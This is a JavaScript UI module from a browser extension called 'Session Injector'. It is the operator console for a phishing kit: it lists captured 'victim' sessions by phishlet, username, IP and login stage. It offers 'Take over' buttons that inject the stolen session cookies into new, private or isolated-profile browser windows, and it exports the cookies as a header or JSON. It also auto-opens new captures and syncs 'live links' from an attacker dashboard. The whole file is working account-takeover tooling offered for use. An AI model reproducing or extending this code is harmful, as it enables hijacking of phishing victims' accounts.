/* Session Injector - shared UI logic for popup + options. */
'use strict';

var SI = (function () {
  var ICO = {
    ext: '<path d="M14 4h6v6"/><path d="M20 4l-9 9"/><path d="M18 14v5a1 1 0 0 1-1 1H5a1 1 0 0 1-1-1V7a1 1 0 0 1 1-1h5"/>',
    win: '<rect x="3" y="4" width="18" height="14" rx="1.6"/><path d="M8 21h8"/>',
    tab: '<rect x="3" y="6" width="18" height="12" rx="1.6"/><path d="M3 10h18"/>',
    ghost: '<path d="M12 3a7 7 0 0 0-7 7v7l2-1.5L9 17l3-1.5L15 17l2-1.5L19 17v-7a7 7 0 0 0-7-7z"/><path d="M10 9.5h.01M14 9.5h.01"/>',
    trash: '<path d="M4 7h16M9 7V5h6v2M6 7l1 13h10l1-13"/>',
    dash: '<rect x="3" y="4" width="18" height="16" rx="1.6"/><path d="M3 9h18M8 14h8"/>',
    chev: '<path d="M9 6l6 6-6 6"/>',
    shield: '<path d="M12 3l7 3v5.2c0 4.3-2.9 8.1-7 9.3-4.1-1.2-7-5-7-9.3V6z"/>',
    paste: '<path d="M9 4h6v3H9z"/><path d="M15 5.5h2A1.5 1.5 0 0 1 18.5 7v12A1.5 1.5 0 0 1 17 20.5H7A1.5 1.5 0 0 1 5.5 19V7A1.5 1.5 0 0 1 7 5.5h2"/>',
    edit: '<path d="M4 20h4l10-10-4-4L4 16z"/><path d="M13.5 6.5l4 4"/>',
    profile: '<rect x="3" y="4" width="18" height="16" rx="2"/><circle cx="12" cy="11" r="3"/><path d="M7 18c1.2-2 3-3 5-3s3.8 1 5 3"/>',
    link: '<path d="M10 13a5 5 0 0 0 7.1 0l2-2a5 5 0 0 0-7.1-7.1l-1.1 1.1"/><path d="M14 11a5 5 0 0 0-7.1 0l-2 2A5 5 0 0 0 12 20.1l1.1-1.1"/>',
    refresh: '<path d="M20 12a8 8 0 1 1-2.3-5.7"/><path d="M20 4v4h-4"/>',
    copy: '<rect x="8" y="8" width="11" height="12" rx="1.6"/><path d="M5 16V5a1 1 0 0 1 1-1h9"/>',
    down: '<path d="M12 3v12"/><path d="M7 11l5 5 5-5"/><path d="M4 20h16"/>',
    x: '<path d="M6 6l12 12M18 6L6 18"/>',
    sync: '<path d="M4 12a8 8 0 0 1 13.7-5.7"/><path d="M20 4v5h-5"/><path d="M20 12a8 8 0 0 1-13.7 5.7"/><path d="M4 20v-5h5"/>'
  };
  function ico(n) { return ICO[n] ? '<svg class="ic" viewBox="0 0 24 24">' + ICO[n] + '</svg>' : ''; }
  function esc(v) {
    if (v === null || v === undefined) return '';
    return String(v).replace(/[&<>"']/g, function (c) {
      return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
    });
  }
  function send(msg, timeout) {
    return new Promise(function (res) {
      var done = false;
      var finish = function (r) {
        if (done) return;
        done = true;
        if (chrome.runtime.lastError) {
          res({ error: 'background: ' + chrome.runtime.lastError.message });
          return;
        }
        res(r || {});
      };
      // a dead worker never calls back; without this the popup stayed blank
      var timer = setTimeout(function () { finish({ error: 'background worker did not answer (try reloading the extension)' }); }, timeout || 1500);
      try {
        chrome.runtime.sendMessage(msg, function (r) { clearTimeout(timer); finish(r); });
      } catch (e) {
        clearTimeout(timer);
        finish({ error: String(e.message || e) });
      }
    });
  }
  function fmt(ts) {
    if (!ts) return '';
    var d = Date.now() - ts;
    if (d < 60000) return Math.max(1, Math.round(d / 1000)) + 's ago';
    if (d < 3600000) return Math.round(d / 60000) + 'm ago';
    if (d < 86400000) return Math.round(d / 3600000) + 'h ago';
    return new Date(ts).toLocaleDateString();
  }
  function toast(msg, kind) {
    var el = document.getElementById('toast');
    if (!el) return;
    el.className = 'toast ' + (kind || 'info');
    el.textContent = msg;
    el.style.display = 'block';
    clearTimeout(el._t);
    el._t = setTimeout(function () { el.style.display = 'none'; }, 3200);
  }
  function copyText(text) {
    if (!text) { toast('nothing to copy', 'info'); return; }
    function fallback() {
      try {
        var ta = document.createElement('textarea');
        ta.value = text;
        document.body.appendChild(ta);
        ta.select();
        document.execCommand('copy');
        ta.remove();
        toast('Copied', 'ok');
      } catch (e) { toast('Copy failed', 'err'); }
    }
    try {
      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(text).then(function () { toast('Copied', 'ok'); }, fallback);
        return;
      }
    } catch (e) { /* fall through */ }
    fallback();
  }
  function downloadJSON(name, obj) {
    try {
      var blob = new Blob([JSON.stringify(obj, null, 2)], { type: 'application/json' });
      var a = document.createElement('a');
      a.href = URL.createObjectURL(blob);
      a.download = name;
      a.click();
      setTimeout(function () { try { URL.revokeObjectURL(a.href); } catch (e) { } }, 1000);
      toast('exported ' + name, 'ok');
    } catch (e) { toast('export failed', 'err'); }
  }
  function cookieHeader(cookies) {
    return (cookies || []).map(function (c) { return c && c.name ? c.name + '=' + c.value : ''; }).filter(Boolean).join('; ');
  }

  var state = null;
  var rendered = false;
  var wide = false;

  function victim(e) {
    return (e && (e.username || e.phishlet)) ? (e.username || '(' + e.phishlet + ')') : 'unknown';
  }

  function linkItem(l) {
    var who = l.username || l.lead_email || ('link ' + String(l.token || '').slice(0, 8));
    var bits = [];
    if (l.provider_label || l.provider_host) bits.push(l.provider_label || l.provider_host);
    else if (l.phishlet || l.kind) bits.push(l.phishlet || l.kind);
    if (l.status) bits.push(l.status);
    bits.push((l.cookie_count || 0) + ' ck');
    if (l.label) bits.push('#' + l.label);
    return '<div class="item link">' + ico('link') +
      '<span class="meta"><span class="t1">' + esc(who) + '</span>' +
      '<span class="t2">' + esc(bits.join(' - ')) + '</span></span>' +
      '<span class="row-actions">' +
      ((l.can_transfer !== false && (l.cookie_count || 0) > 0)
        ? '<button class="btn xs primary" data-act="link-takeover" data-token="' + esc(l.token) + '" title="Transfer these cookies locally">Take over</button>'
        : '') +
      (l.takeover_url ? '<button class="btn xs" data-act="link-open" data-url="' + esc(l.takeover_url) + '" title="Open the saved live link">Open</button>' : '') +
      (l.takeover_url ? '<button class="btn xs" data-act="link-copy" data-url="' + esc(l.takeover_url) + '" title="Copy live link">' + ico('copy') + '</button>' : '') +
      '<button class="btn xs danger" data-act="remove-link" data-token="' + esc(l.token) + '" title="Hide from the extension list (keeps the live link)">' + ico('x') + '</button>' +
      '</span></div>';
  }

  function sessionItem(e) {
    var sub = '#' + esc(e.id) + ' ' + esc(e.provider || e.phishlet || '') +
      (e.kind ? ' ' + esc(e.kind) : '') + (e.ip ? ' ' + esc(e.ip) : '') + ' ' + fmt(e.at);
    return '<div class="item" data-act="open-recent" data-id="' + esc(e.id) + '">' +
      ico('shield') +
      '<span class="meta"><span class="t1">' + esc(victim(e)) + '</span>' +
      '<span class="t2">' + sub + '</span></span>' +
      '<span class="row-actions">' +
      '<span class="badge mut">' + (e.count || 0) + ' ck</span>' +
      '<button class="btn xs" data-act="remove-recent" data-id="' + esc(e.id) + '" title="Remove from recent">' + ico('x') + '</button>' +
      '<span class="go">' + ico('chev') + '</span></span></div>';
  }

  function modeBtns(id, cur) {
    function b(mode, label, icon, primary, title) {
      return '<button class="btn' + (primary ? ' primary' : '') + '" title="' + title + '" data-act="open-mode" data-id="' + esc(id) + '" data-mode="' + mode + '">' +
        ico(icon) + ' ' + label + '</button>';
    }
    var hostOk = !!(state && state.host && state.host.ok && state.host.canProfile);
    var grid = hostOk ? 'grid2' : 'grid3';
    return '<div class="' + grid + '">' +
      b('normal', 'New window', 'win', cur === 'normal', 'a new normal window (shares your cookie jar)') +
      b('incognito', 'Private', 'ghost', cur === 'incognito', 'a private window with its own cookie jar') +
      b('here', 'This tab', 'tab', cur === 'here', 'reuse this tab, no new window') +
      (hostOk ? b('profile', 'Own profile', 'profile', cur === 'profile', 'launch a dedicated browser profile (fully isolated)') : '') +
      '</div>';
  }

  function stageLine(s) {
    if (!s) return '';
    var st = s.stage === undefined ? 0 : s.stage;
    if (st >= 3) return '<span class="badge ok">authenticated</span>';
    if (st === 2) return '<span class="badge acc">password only</span>';
    if (st === 1) return '<span class="badge mut">email only</span>';
    return '<span class="badge mut">visited</span>';
  }

  function render() {
    var st = state || {};
    var set = st.settings || {};
    var recent = st.recent || [];
    var links = st.links || [];
    var cur = st.current || null;
    var wins = st.windows || [];
    var host = st.host || {};

    var h = '';
    if (st.error) h += '<div class="sec"><div class="note warn">' + esc(st.error) + '</div></div>';

    h += '<div class="sec toolbar">' +
      '<button class="btn sm" data-act="refresh" title="Refresh extension state">' + ico('refresh') + ' Refresh</button>' +
      '<button class="btn sm" data-act="sync" title="Pull saved live links from the dashboard">' + ico('sync') + ' Sync</button>' +
      '<button class="btn sm" data-act="paste" title="Paste cookies or a cookie export">' + ico('paste') + ' Paste</button>' +
      '<button class="btn sm" data-act="options" title="Extension settings">' + ico('edit') + ' Settings</button>' +
      '</div>';

    h += '<div class="sec"><div class="lbl">Status' +
      (set.dashboardUrl ? '<span class="right mono">' + esc(String(set.dashboardUrl).replace(/^https?:\/\//, '')) + '</span>' : '') +
      '</div><div class="card">' +
      '<div class="row" style="margin-bottom:6px"><span class="dot ' + (st.connected ? 'on' : '') + '"></span>' +
      '<span>' + (st.connected ? 'Dashboard connected' : 'No dashboard tab open') + '</span></div>';
    if (!wins.length) {
      h += '<div class="row"><span class="dot"></span><span class="muted">No takeover window open</span></div>';
    } else {
      wins.forEach(function (w) {
        var deg = w.actual !== w.kind;
        h += '<div class="row" style="margin-top:4px"><span class="dot ' + (w.actual === 'incognito' ? 'on' : 'warn') + '"></span>' +
          '<span class="muted">' + (w.kind === 'incognito' ? 'Private' : 'Normal') + ' window' +
          (deg ? ' (private unavailable)' : '') + '</span>' +
          '<button class="btn sm" data-act="focus" data-id="' + w.id + '">Focus</button></div>';
        if (deg) {
          h += '<div class="hint dim" style="margin:2px 0 0 14px">This browser refused a private window, so a normal one was used. ' +
            'In <b>chrome://extensions</b> open Details and turn on "Allow in incognito" (Brave: "Allow in Private").</div>';
        }
      });
    }
    h += '</div></div>';

    if (wide) {
      h += '<div class="sec"><div class="lbl">Dedicated profiles</div><div class="card">' +
        '<div class="row"><span class="dot ' + (host.ok ? 'on' : 'warn') + '"></span><span class="muted">' +
        (host.ok ? 'host ready - launches ' + esc((host.browser || '').split(/[\\/]/).pop() || 'a browser') : 'host not installed') + '</span></div>' +
        (host.ok && host.canProfile
          ? '<div class="hint dim" style="margin-top:6px">"Own profile" starts a separate browser profile per session, with this extension force-loaded into it, so every takeover is completely isolated - including from each other.</div>'
          : '<div class="hint dim" style="margin-top:6px">' + (host.ok
            ? 'Firefox has no --load-extension, so a fresh profile cannot be given this extension. Windows are used instead. (Set "forceProfile": true in host.json to try it.)'
            : 'An extension cannot create a browser profile. Run <b>extension/host/install.bat</b> (or <b>install.sh</b>) once to enable real, independent profiles. Until then use a window.') + '</div>') +
        (host.error && !host.ok ? '<div class="hint dim" style="margin-top:4px">' + esc(host.error) + '</div>' : '') +
        '<div class="actions" style="margin-top:8px"><button class="btn" data-act="host-register">Re-register host</button></div>' +
        '</div></div>';
    }

    h += '<div class="sec"><div class="lbl">Live links' +
      '<span class="right"><span class="dim mono">' + links.length + '</span> <a data-act="sync">sync</a></span></div>';
    if (!links.length) {
      h += '<div class="empty">No live links yet. Open the dashboard Live links tab or press Sync.</div>';
    } else {
      h += '<div class="list">' + links.slice(0, wide ? 50 : 4).map(linkItem).join('') + '</div>';
      if (links.length > 4 && !wide) {
        h += '<div class="hint dim" style="margin-top:5px">' + links.length + ' saved links - open Settings to see all.</div>';
      }
    }
    h += '</div>';

    if (cur) {
      h += '<div class="sec"><div class="lbl">Selected session</div><div class="card">' +
        '<div class="kv"><span class="k">Session</span><span class="v">#' + esc(cur.sessionId) + '</span>' +
        '<span class="k">Phishlet</span><span class="v">' + esc(cur.phishlet || '-') + '</span>' +
        '<span class="k">Status</span><span class="v">' + stageLine(cur) + '</span></div>' +
        (cur.usable === false ? '<div class="hint dim" style="margin:6px 0 0">The provider never confirmed the login. Taking over may still work, but often will not.</div>' : '') +
        '<div class="hint dim" style="margin:8px 0 6px">Open in:</div>' +
        modeBtns(cur.sessionId, set.mode) +
        '</div></div>';
    }

    if (st.active) {
      var actRec = recent.filter(function (x) { return String(x.id) === String(st.active.id); })[0];
      h += '<div class="sec"><div class="lbl">Live: ' + esc(st.active.name || victim(st.active)) + '</div><div class="card">' +
        '<div class="kv"><span class="k">Victim</span><span class="v">' + esc(victim(st.active)) + '</span>' +
        '<span class="k">Session</span><span class="v">#' + esc(st.active.id) + '</span>' +
        (st.active.provider ? '<span class="k">Provider</span><span class="v">' + esc(st.active.provider) + '</span>' : '') +
        (st.active.kind ? '<span class="k">Kind</span><span class="v">' + esc(st.active.kind) + '</span>' : '') +
        '<span class="k">Where</span><span class="v">' + esc(st.active.where || '-') + '</span>' +
        '<span class="k">Since</span><span class="v">' + fmt(st.active.at) + '</span></div>' +
        '<div class="field" style="margin-top:8px"><label class="dim" style="font-size:10.5px">Window name</label>' +
        '<div class="row"><input type="text" id="rename" value="' + esc(st.active.name || '') + '" placeholder="e.g. alice">' +
        '<button class="btn sm" data-act="rename">Set</button></div></div>' +
        '<div class="grid2" style="margin-top:6px">' +
        '<button class="btn" data-act="focus-live">' + ico('win') + ' Focus</button>' +
        '<button class="btn danger" data-act="clear">' + ico('trash') + ' Clear cookies</button>' +
        '</div>' +
        (actRec ? '<div class="actions" style="margin-top:6px">' +
          '<button class="btn sm" data-act="copy-active">' + ico('copy') + ' Copy Cookie header</button>' +
          '<button class="btn sm" data-act="export-active">' + ico('down') + ' Export JSON</button>' +
          '</div>' : '') +
        '</div></div>';
    }

    h += '<div class="sec"><div class="lbl">Recent sessions' +
      '<span class="right"><a data-act="clear-recent">clear</a> <a data-act="paste">' + ico('paste') + ' paste cookies</a></span></div>';
    if (!recent.length) {
      h += '<div class="empty">Nothing yet. Take over a session or live link from the dashboard, or paste cookies.</div>';
    } else {
      h += '<div class="list">' + recent.slice(0, wide ? 50 : 4).map(sessionItem).join('') + '</div>';
      if (recent.length > 4 && !wide) {
        h += '<div class="hint dim" style="margin-top:5px">' + recent.length + ' recent - open Settings to see all.</div>';
      }
    }
    h += '</div>';

    h += '<div class="sec"><div class="lbl">Behaviour</div><div class="card">' +
      '<label class="sw mb8" style="padding:2px 0"><input type="checkbox" data-set="autoOpen"' + (set.autoOpen ? ' checked' : '') + '><span class="track"></span>' +
      '<span>Auto-open new captures</span></label>' +
      (set.autoOpen && !set.dashboardUrl ? '<div class="hint dim" style="margin:-2px 0 8px">Needs a dashboard URL and login below.</div>' : '') +
      '<div class="field" style="margin:8px 0 0"><label class="dim" style="font-size:10.5px">Where a takeover opens</label>' +
      '<select data-set="mode">' +
      '<option value="normal"' + (set.mode === 'normal' ? ' selected' : '') + '>Normal window (shares your cookie jar)</option>' +
      '<option value="incognito"' + (set.mode === 'incognito' ? ' selected' : '') + '>Private window (own cookie jar)</option>' +
      (host.ok && host.canProfile ? '<option value="profile"' + (set.mode === 'profile' ? ' selected' : '') + '>Own browser profile (fully isolated)</option>' : '') +
      '<option value="here"' + (set.mode === 'here' ? ' selected' : '') + '>This tab</option>' +
      '</select></div>' +
      '<label class="sw" style="padding:6px 0 0"><input type="checkbox" data-set="tabGroups"' + (set.tabGroups ? ' checked' : '') + '><span class="track"></span>' +
      '<span>Group the tabs and label them</span></label>' +
      '<div class="field" style="margin-top:8px"><label class="dim" style="font-size:10.5px">Window name prefix</label>' +
      '<input type="text" data-set="namePrefix" value="' + esc(set.namePrefix || '') + '" placeholder="optional, e.g. camp-"></div>' +
      '<div class="actions"><button class="btn" data-act="save">Save</button>' +
      '<button class="btn danger" data-act="close-windows">Close windows</button>' +
      '</div>' +
      '</div></div>';

    if (wide) {
      h += '<div class="sec"><div class="lbl">Dashboard link</div><div class="card">' +
        '<div class="field"><label class="dim" style="font-size:10.5px">Base URL</label><input type="text" data-set="dashboardUrl" value="' + esc(set.dashboardUrl || '') + '" placeholder="http://127.0.0.1:5000"></div>' +
        '<div class="grid2"><div class="field"><label class="dim" style="font-size:10.5px">User</label><input type="text" data-set="user" value="' + esc(set.user || '') + '"></div>' +
        '<div class="field"><label class="dim" style="font-size:10.5px">Password</label><input type="password" data-set="pass" value="' + esc(set.pass || '') + '"></div></div>' +
        '<div class="hint dim">Lets the popup take over any session or live link without the dashboard tab open.</div>' +
        '<div id="dashStatus" class="hint dim" style="margin-top:6px"></div>' +
        '<div class="actions" style="margin-top:9px"><button class="btn" data-act="save">Save</button>' +
        '<button class="btn" data-act="test-dash">Test connection</button>' +
        '<button class="btn" data-act="open-dash">' + ico('dash') + ' Open dashboard</button></div></div></div>';

      h += '<div class="sec"><div class="lbl">Data and maintenance</div><div class="card">' +
        '<div class="hint dim" style="margin-bottom:8px">Removing recent items or resetting settings never deletes anything on the server.</div>' +
        '<div class="actions">' +
        '<button class="btn sm" data-act="clear-recent">Clear recent</button>' +
        '<button class="btn sm" data-act="clear">Clear transferred cookies</button>' +
        '<button class="btn sm" data-act="close-windows">Close windows</button>' +
        '<button class="btn sm danger" data-act="reset-settings">Reset settings</button>' +
        '</div></div></div>';
    }

    document.getElementById('main').innerHTML = h;
    var f = document.getElementById('foot');
    if (f) {
      f.innerHTML =
        '<a data-act="open-dash">' + ico('dash') + ' Dashboard</a>' +
        '<span class="dim" style="margin-left:12px">opens in ' +
        esc(set.mode === 'incognito' ? 'a private window' : set.mode === 'profile' ? 'its own profile' : set.mode === 'here' ? 'this tab' : 'a new window') +
        '</span>' +
        (wide ? '' : '<a data-act="options" style="margin-left:auto">Settings</a>');
    }
  }

  function after(r) {
    if (!r) r = {};
    if (r.error) { toast(r.error, 'err'); return refresh(); }
    toast((r.success || 0) + ' cookies -> ' + (r.where || '') + (r.failed ? ', ' + r.failed + ' failed' : '') +
      (r.cleared ? ' (' + r.cleared + ' stale cleared)' : ''), r.failed ? 'info' : 'ok');
    if (r.degraded) toast('private window unavailable - used a normal window', 'info');
    return refresh();
  }

  function openById(id, mode) {
    return send({ action: 'injectById', id: id, mode: mode }, 8000).then(function (r) { return after(r); });
  }

  function refresh() {
    return Promise.all([
      send({ action: 'state' }),
      new Promise(function (res) {
        // callback style: Firefox's chrome.* does not return promises
        try { chrome.storage.local.get(['dashboardConnected', 'currentSession'], function (r) { res(r || {}); }); }
        catch (e) { res({}); }
      }),
    ]).then(function (r) {
      var st = r[0] || {};
      var ls = r[1] || {};
      st.connected = !!ls.dashboardConnected;
      st.current = ls.currentSession || null;
      state = st;
      if (!state.settings) state.settings = {};
      rendered = true;
      render();
    }).catch(function (e) {
      // never leave a blank popup: say what failed and keep the way in
      rendered = true;
      var main = document.getElementById('main');
      if (!main) return;
      main.innerHTML = '<div class="wrap"><div class="note warn">Worker unreachable: ' + esc(e && e.message || e) +
        '</div><div class="note">Reload the extension on <b>chrome://extensions</b> (the ? on its row), then reopen this popup. If it stays like this, open "service worker" there and send me the error.</div>' +
        '<div class="row"><a data-act="paste">paste cookies</a><a data-act="options">options</a></div></div>';
    });
  }

  function activeRecent() {
    if (!state || !state.active) return null;
    return (state.recent || []).filter(function (x) { return String(x.id) === String(state.active.id); })[0] || null;
  }

  var ACTIONS = {
    refresh: function () { refresh(); },
    sync: function () {
      toast('syncing live links…', 'info');
      send({ action: 'syncDashboard' }, 8000).then(function (r) {
        if (r.error) toast(r.error, 'err');
        else toast('synced ' + (r.count || 0) + ' live link' + (r.count === 1 ? '' : 's'), 'ok');
        refresh();
      });
    },
    'open-mode': function (id, el) {
      return openById(id, el.getAttribute('data-mode'));
    },
    'link-takeover': function (id, el) {
      var token = (el && el.getAttribute('data-token')) || id;
      toast('transferring live link…', 'info');
      return send({ action: 'injectLink', token: token, mode: state.settings.mode }, 10000).then(function (r) { return after(r); });
    },
    'link-open': function (id, el) { chrome.tabs.create({ url: el.getAttribute('data-url') }); },
    'link-copy': function (id, el) { copyText(el.getAttribute('data-url')); },
    'remove-link': function (id, el) {
      var token = (el && el.getAttribute('data-token')) || id;
      send({ action: 'linkRemove', token: token }).then(function () { toast('hidden from extension', 'ok'); refresh(); });
    },
    'open-recent': function (id) {
      var e = (state.recent || []).find(function (x) { return String(x.id) === String(id); });
      if (e && e.cookies && e.cookies.length) {
        return send({
          action: 'inject', mode: state.settings.mode,
          payload: {
            session_id: e.id, phishlet: e.phishlet, username: e.username, remote_addr: e.ip,
            target_url: e.target_url, cookies: e.cookies, provider_label: e.provider || '',
            link_token: e.linkToken || '', link_label: e.label || ''
          }
        }, 8000).then(function (r) { return after(r); });
      }
      return openById(id, state.settings.mode);
    },
    'remove-recent': function (id) {
      send({ action: 'removeRecent', id: id }).then(function () { refresh(); });
    },
    'clear-recent': function () {
      if (window.confirm && !window.confirm('Clear recent sessions from the extension?')) return;
      send({ action: 'clearRecent' }).then(function () { toast('recent cleared', 'ok'); refresh(); });
    },
    paste: function () {
      chrome.windows.create({ url: chrome.runtime.getURL('paste.html'), type: 'popup', width: 540, height: 700 });
    },
    rename: function () {
      var el = document.getElementById('rename');
      if (!el) return;
      send({ action: 'rename', name: el.value }).then(function (r) { toast(r.error || 'named "' + esc(r.name) + '"', r.error ? 'err' : 'ok'); refresh(); });
    },
    clear: function () { send({ action: 'clearIsolated' }).then(function (r) { toast('cleared ' + (r.cleared || 0) + ' cookies', 'ok'); refresh(); }); },
    'close-windows': function () { send({ action: 'closeWindows' }).then(function (r) { toast('closed ' + (r.closed || 0) + ' window(s)', 'ok'); refresh(); }); },
    focus: function (id) { chrome.windows.update(Number(id), { focused: true }); },
    'focus-live': function () { if (state.active && state.active.winId) chrome.windows.update(state.active.winId, { focused: true }); },
    options: function () { chrome.runtime.openOptionsPage(); },
    'host-register': function () {
      toast('registering host…', 'info');
      send({ action: 'hostInstall' }).then(function (r) {
        if (r.error) toast(r.error, 'err');
        else toast('host registered (' + (r.extId || '') + ')', 'ok');
        refresh();
      });
    },
    'open-dash': function () {
      var u = (state.settings.dashboardUrl || '').replace(/\/+$/, '');
      if (u) chrome.tabs.create({ url: u }); else toast('set a dashboard url first', 'info');
    },
    'test-dash': function () {
      toast('testing dashboard…', 'info');
      send({ action: 'dashboardTest' }, 8000).then(function (r) {
        var el = document.getElementById('dashStatus');
        if (r.error) {
          if (el) el.textContent = 'Connection failed: ' + r.error;
          toast(r.error, 'err');
        } else {
          if (el) el.textContent = 'Connected: ' + (r.user || 'ok') + (r.version ? ' - ' + r.version : '');
          toast('connected as ' + (r.user || 'dashboard'), 'ok');
        }
      });
    },
    'reset-settings': function () {
      if (window.confirm && !window.confirm('Reset extension settings to defaults? Dashboard URL is kept.')) return;
      send({ action: 'resetSettings' }).then(function () { toast('settings reset', 'ok'); refresh(); });
    },
    'copy-active': function () {
      var e = activeRecent();
      if (!e) { toast('no stored cookies for this session', 'info'); return; }
      copyText(cookieHeader(e.cookies || []));
    },
    'export-active': function () {
      var e = activeRecent();
      if (!e) { toast('no stored cookies for this session', 'info'); return; }
      downloadJSON('session_' + e.id + '_cookies.json', e.cookies || []);
    },
    save: function () {
      var patch = {};
      document.querySelectorAll('[data-set]').forEach(function (el) {
        patch[el.getAttribute('data-set')] = el.type === 'checkbox' ? el.checked : el.value.trim();
      });
      send({ action: 'settings', patch: patch }).then(function () { toast('saved', 'ok'); refresh(); });
    }
  };

  function mount(isWide) {
    wide = !!isWide;
    document.body.className = wide ? 'options' : 'popup';
    // paint something immediately; a dead worker must not leave a blank box
    var boot = document.getElementById('main');
    if (boot) {
      boot.innerHTML = '<div class="wrap"><div class="card"><div class="row"><span class="dot"></span>' +
        '<span class="muted">starting…</span></div></div>' +
        '<div class="row" style="margin-top:8px"><a data-act="paste">paste cookies</a>' +
        (wide ? '' : '<a data-act="options">options</a>') + '</div></div>';
    }
    document.addEventListener('click', function (e) {
      var el = e.target.closest ? e.target.closest('[data-act]') : null;
      if (!el) return;
      var act = el.getAttribute('data-act');
      var fn = ACTIONS[act];
      if (fn) { e.preventDefault(); if (act !== 'refresh') e.stopPropagation(); fn(el.getAttribute('data-id'), el); }
    });
    document.addEventListener('keydown', function (e) {
      if (e.key === 'Enter' && e.target && e.target.id === 'rename') { e.preventDefault(); ACTIONS.rename(); }
    });
    document.addEventListener('change', function (e) {
      var el = e.target;
      if (!el.hasAttribute || !el.hasAttribute('data-set')) return;
      if (el.type === 'checkbox' || el.tagName === 'SELECT') {
        var patch = {};
        patch[el.getAttribute('data-set')] = el.type === 'checkbox' ? el.checked : el.value;
        send({ action: 'settings', patch: patch }).then(refresh);
      }
    });
    chrome.storage.onChanged.addListener(function (c, area) { if (area === 'local') refresh(); });
    setTimeout(function () {
      if (rendered || !boot) return;
      boot.innerHTML = '<div class="wrap"><div class="note warn">The background worker is not responding.</div>' +
        '<div class="note">On <b>chrome://extensions</b> press ? on the Session Injector row and reopen this popup. If it stays, click <b>service worker</b> on that row and read the error.</div>' +
        '<div class="row"><a data-act="paste">paste cookies</a>' + (wide ? '' : '<a data-act="options">options</a>') + '</div></div>';
    }, 4000);
    refresh().catch(function () {});
  }

  return { mount: mount, refresh: refresh, esc: esc, send: send, toast: toast };
})();
